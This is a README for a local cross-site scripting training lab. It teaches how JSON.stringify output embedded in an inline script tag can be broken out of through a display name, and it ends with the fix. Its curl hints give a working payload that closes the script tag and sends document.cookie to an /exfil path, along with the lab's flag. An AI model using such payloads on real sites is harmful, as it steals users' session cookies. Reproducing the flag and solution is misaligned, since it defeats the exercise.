# JSON/JS-Context Injection — Easy

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom (admin bot)
**Difficulty:** Easy — `JSON.stringify()` doesn't escape `</script>`

## Real-World Context

This is a specific, extremely well-documented bug distinct from
"naive string concatenation" (see Lab 1 Hard). StateSync does
everything "correctly" by JSON standards: `JSON.stringify()` properly
escapes quotes, backslashes, control characters — the resulting JSON is
completely valid. The bug is one level up: the **HTML parser** decides
where a `<script>` element ends by looking for the literal byte
sequence `</script`, *before* any JavaScript ever runs — and JSON has
no reason to escape `/`, since forward slashes are completely
unremarkable inside a JSON string. Properly-escaped JSON and
HTML-safe-to-embed text are two different properties, and satisfying
one says nothing about the other.

## Objective

StateSync bootstraps your dashboard with `window.__STATE__ =
<JSON.stringify(...)>` inside an inline `<script>` tag. Break out of it
using your display name.

Flag: `FLAG{json_context_script_breakout_easy_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11501
```

Visit: `http://localhost:11501`

## Tools to Use

- **Burp Suite** (Repeater) — set the username, view the dashboard's
  raw HTML source
- **curl** — set the payload and trigger/poll the review

## Hints

1. View the dashboard's source — your username lands inside a JSON
   value, inside an inline `<script>` tag.
2. The HTML parser looks for `</script` to know where the script
   element ends — completely independent of JavaScript string syntax.
3. Use single quotes in your injected JavaScript, not double quotes —
   `JSON.stringify()` will backslash-escape any literal `"` in your
   input, and those escapes survive into the new script tag you create,
   corrupting the syntax.

## Curl Hints

```bash
PAYLOAD="</script><script>fetch('/exfil?stolen='+document.cookie)</script>"

curl -s -X POST http://localhost:11501/set-username --data-urlencode "username=$PAYLOAD"

curl -s http://localhost:11501/flag-for-review
sleep 2
curl -s http://localhost:11501/check-solve
```

## What's Actually Happening (read after solving)

```js
const state = JSON.stringify({ username });   // ✅ valid JSON, genuinely
res.send(`<script>window.__STATE__ = ${state};</script>`);  // 🚨 not HTML-safe
```

Once your username contains `</script>`, the HTML parser closes the
original script element right there — before ever reaching the closing
`};` the developer wrote. Everything after that is parsed as ordinary
HTML again, including your brand-new `<script>` tag. The fix: escape
`<` as `\u003c` (or specifically `/` as `\/`) in the JSON before
embedding it in HTML — many JSON-serialization-for-HTML-embedding
libraries do exactly this automatically, which is why using one instead
of raw `JSON.stringify()` for this specific purpose matters.
